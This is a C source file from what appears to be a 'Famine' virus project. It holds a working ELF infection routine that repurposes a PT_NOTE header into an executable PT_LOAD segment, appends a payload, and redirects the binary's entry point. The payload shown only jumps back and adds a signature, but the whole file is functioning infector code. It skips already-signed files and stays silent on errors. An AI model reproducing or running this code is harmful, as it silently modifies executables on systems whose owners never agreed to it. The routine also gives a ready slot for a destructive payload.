/* inject.c - PT_NOTE -> PT_LOAD repurpose, payload append, entry redirect. */

#include "famine.h"

#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <unistd.h>

/* read(2) loop that resumes on EINTR and handles partial reads. */
static ssize_t	read_full(int fd, void *buf, size_t count)
{
	size_t	total;
	ssize_t	n;

	total = 0;
	while (total < count)
	{
		n = read(fd, (char *)buf + total, count - total);
		if (n < 0)
		{
			if (errno == EINTR)
				continue ;
			return (-1);
		}
		if (n == 0)
			break ;
		total += (size_t)n;
	}
	return ((ssize_t)total);
}

/* write(2) loop that resumes on EINTR and handles partial writes. */
static ssize_t	write_full(int fd, const void *buf, size_t count)
{
	size_t	total;
	ssize_t	n;

	total = 0;
	while (total < count)
	{
		n = write(fd, (const char *)buf + total, count - total);
		if (n < 0)
		{
			if (errno == EINTR)
				continue ;
			return (-1);
		}
		if (n == 0)
			break ;
		total += (size_t)n;
	}
	return ((ssize_t)total);
}

/* Emit `jmp rel32` back to orig_entry + signature; fits=0 if out of range. */
static size_t	build_payload(unsigned char *out, uint64_t new_vaddr,
			uint64_t orig_entry, int *fits_in_rel32)
{
	int64_t		rel;
	int32_t		rel32;
	const char	*sig;
	size_t		sig_len;

	rel = (int64_t)orig_entry - (int64_t)(new_vaddr + 5);
	if (rel < (int64_t)INT32_MIN || rel > (int64_t)INT32_MAX)
	{
		*fits_in_rel32 = 0;
		return (0);
	}
	*fits_in_rel32 = 1;
	rel32 = (int32_t)rel;
	out[0] = 0xE9;
	memcpy(out + 1, &rel32, sizeof(rel32));
	sig = FAMINE_SIGNATURE;
	sig_len = strlen(sig) + 1;
	memcpy(out + 5, sig, sig_len);
	return (5 + sig_len);
}

/* Turn the chosen PT_NOTE entry into a loadable R+X segment. */
static void	patch_phdr(Elf64_Phdr *phdr, uint64_t new_offset,
			uint64_t new_vaddr, uint64_t payload_size)
{
	phdr->p_type = PT_LOAD;
	phdr->p_flags = PF_R | PF_X;
	phdr->p_offset = new_offset;
	phdr->p_vaddr = new_vaddr;
	phdr->p_paddr = new_vaddr;
	phdr->p_filesz = payload_size;
	phdr->p_memsz = payload_size;
	phdr->p_align = FAMINE_PAGE_SIZE;
}

/* Patch headers in memory; returns 0 done, 1 already signed, -1 skip. */
static int	infect_buffer(unsigned char *buf, size_t file_size,
			unsigned char *payload, size_t *payload_size_out,
			uint64_t *orig_size_out)
{
	Elf64_Ehdr	*ehdr;
	Elf64_Phdr	*phdrs;
	size_t		note_idx;
	uint64_t	max_vaddr_end;
	uint64_t	new_offset;
	uint64_t	new_vaddr;
	size_t		payload_size;
	int			fits;

	if (!famine_elf_is_supported(buf, file_size))
		return (-1);
	if (famine_elf_already_signed(buf, file_size))
		return (1);
	if (!famine_elf_find_note(buf, file_size, &note_idx, &max_vaddr_end))
		return (-1);
	ehdr = (Elf64_Ehdr *)buf;
	phdrs = (Elf64_Phdr *)(buf + ehdr->e_phoff);
	new_offset = (uint64_t)file_size;
	new_vaddr = ((max_vaddr_end + FAMINE_VADDR_GAP) & ~(FAMINE_PAGE_SIZE - 1))
		| (new_offset & (FAMINE_PAGE_SIZE - 1));
	payload_size = build_payload(payload, new_vaddr, ehdr->e_entry, &fits);
	if (!fits)
		return (-1);
	patch_phdr(&phdrs[note_idx], new_offset, new_vaddr, payload_size);
	ehdr->e_entry = new_vaddr;
	*payload_size_out = payload_size;
	*orig_size_out = (uint64_t)file_size;
	return (0);
}

/* Read a file, infect it in place, commit; silent on every error path. */
int	famine_infect_file(const char *path)
{
	int				fd;
	struct stat		st;
	unsigned char	*buf;
	unsigned char	payload[256];
	size_t			payload_size;
	uint64_t		orig_size;
	int				rc;

	fd = open(path, O_RDWR);
	if (fd < 0)
		return (-1);
	if (fstat(fd, &st) != 0 || !S_ISREG(st.st_mode)
		|| st.st_size < (off_t)sizeof(Elf64_Ehdr))
	{
		close(fd);
		return (-1);
	}
	buf = (unsigned char *)malloc((size_t)st.st_size);
	if (!buf)
	{
		close(fd);
		return (-1);
	}
	if (read_full(fd, buf, (size_t)st.st_size) != (ssize_t)st.st_size)
	{
		free(buf);
		close(fd);
		return (-1);
	}
	rc = infect_buffer(buf, (size_t)st.st_size, payload,
			&payload_size, &orig_size);
	if (rc != 0)
	{
		free(buf);
		close(fd);
		return (rc);
	}
	if (lseek(fd, 0, SEEK_SET) != 0
		|| write_full(fd, buf, orig_size) != (ssize_t)orig_size
		|| write_full(fd, payload, payload_size)
			!= (ssize_t)payload_size)
	{
		/* Roll back to the original length on partial write. */
		int rb = ftruncate(fd, (off_t)orig_size);
		(void)rb;
		free(buf);
		close(fd);
		return (-1);
	}
	free(buf);
	close(fd);
	return (0);
}
